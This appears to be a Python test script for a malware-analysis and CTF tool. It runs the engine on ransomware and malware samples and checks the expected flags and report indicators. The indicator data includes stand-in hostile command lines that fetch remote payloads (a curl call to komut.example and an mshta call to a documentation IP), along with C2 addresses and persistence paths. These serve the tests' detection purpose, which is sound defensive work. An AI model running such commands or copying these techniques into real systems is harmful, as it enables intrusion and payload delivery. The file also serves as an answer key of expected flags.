"""python3 tests/testler.py quick|deep [ad]   (örnekler: ../examples)"""
import contextlib
import io
import os
import re
import sys
import tempfile
import time
import traceback
import zipfile
from concurrent.futures import ProcessPoolExecutor

B = os.path.dirname(os.path.abspath(__file__))
K = os.path.join(B, "..")
sys.path[:0] = [K] + [os.path.join(K, "..", a) for a in ("ReverseLens", "ForensicsLens", "StegoLens", "FlagLens")]
DIGER = {"electron_asar.zip": "electron_asar"}
FIDYE = {"fidye_komut_satiri": "fidye_komut_satiri", "fidye_xor_linux": "xor_tekrar", "fidye_zincirleme": "zincir_xor", "fidye_saat_tohumu.zip": "saat_tohum", "fidye_tarih_tohumu.zip": "fidye_tarih_tohumu", "fidye_rastgele_iv": "rastgele_iv", "fidye_windows_rc4": "w_rc4", "fidye_windows_cryptoapi": "w_capi", "fidye_windows_bcrypt": "w_bcrypt", "fidye_cpp": "cpp_vektor", "fidye_kendi_aes": "c_aes_cbc", "fidye_xtea": "c_xtea", "fidye_karistirma": "n_karistir", "fidye_csharp": "cs_rijndael", "fidye_python_fernet": "py_fernet_anahtar", "fidye_python_aes_pyc": "py_aes_cbc", "fidye_bash_openssl": "sh_openssl", "fidye_powershell": "ps_aes", "fidye_javascript": "js_aes", "programsiz_png": "yalniz_png"}
RAPOR = {"indirici.exe": ["http://kedi-guncelle.example/dosya/guncelleme.exe", "Global\\KediMutex77", "downloader"], "soket.exe": ["komuta.example:4443", "MERHABA|"], "gizlenen.exe": ["notepad.exe: içine 76 bayt", "192.0.2.44:8081", "Process injector"], "bosaltan.exe": ["svchost.exe: askıya", "T1055.012"], "kalici.exe": ["Run\\KediGuncelle = C:\\Users\\Public\\kedi.exe", "Keylogger"], "birakan.exe": ["merhaba.exe", "Dropper"], "ajan.exe": ["panel.kapi.example:5577", "Kapi_Mutex_9f3", "resim.png", "BILGI|"], "casus.py": ["198.51.100.23:9001", "liste.pdf"], "fatura.bat": ["http://203.0.113.9:8080/adim2.ps1", "KediGorev"], "fatura.vbs": ["http://belge.example/fatura.exe"], "fatura.pdf": ["http://pdf.example/ek.docm", "OpenAction"], "fatura.doc": ["http://makro.example/yukle.exe", "kendiliğinden"], "silinmis_makro.doc": ["VBA stomping", "curl http://komut.example:8080/adim2.txt", "Bağlandığı adres: http://komut.example"], "fatura.lnk": ["mshta http://192.0.2.90/a.hta"], "elf_ajan": ["103.0.113.55:31337", "[kworker/0:1]"]}


def dene(is_):
    y, mod = is_
    from flaglens.bicim import Bicim
    from zararlilens.motor import Motor
    d, t, h = tempfile.mkdtemp(), time.time(), ""
    m = Motor(Bicim(["stmctf"]), mod == "deep", 200 if mod == "quick" else 900, os.path.join(d, "s"))
    r = ""
    try:
        with contextlib.redirect_stdout(io.StringIO()):
            m.yol_ekle(y)
            m.calis()
            m.son()
            m.r.yaz(m.t)
            r = "\n".join(m.zr.yaz(m.t))
    except Exception:
        h = traceback.format_exc()[-600:]
    k = [a for a, b in m.t.flagler.items() if b.guven == "kesin"]
    return os.path.basename(y), round(time.time() - t, 1), k, h, r


if __name__ == "__main__":
    mod = sys.argv[1] if len(sys.argv) > 1 else "quick"
    kl = os.path.join(K, "examples")
    ds = [os.path.join(kl, a) for a in sorted(FIDYE) + sorted(DIGER)]
    g = tempfile.mkdtemp()
    with zipfile.ZipFile(os.path.join(kl, "rapor_ornekleri.zip")) as z:
        z.extractall(g, pwd=b"infected")
    ds += [os.path.join(g, a) for a in sorted(RAPOR)]
    ds = [y for y in ds if len(sys.argv) < 3 or re.search(sys.argv[2], os.path.basename(y))]
    ok = 0
    with ProcessPoolExecutor(2) as p:
        for ad, sn, k, h, r in p.map(dene, [(y, mod) for y in ds]):
            eksik = [x for x in RAPOR.get(ad, []) if x not in r]
            iyi = not h and not eksik and (k == ["STMCTF{" + FIDYE[ad] + "}"] if ad in FIDYE else k == ["STMCTF{" + DIGER[ad] + "}"] if ad in DIGER else k == (["STMCTF{dropper_icinden}"] if ad == "birakan.exe" else []))
            ok += iyi
            print("TAMAM" if iyi else "SORUN", ad, sn, "sn", "" if iyi else (k, eksik, h))
    print(ok, "/", len(ds))
    sys.exit(ok != len(ds))
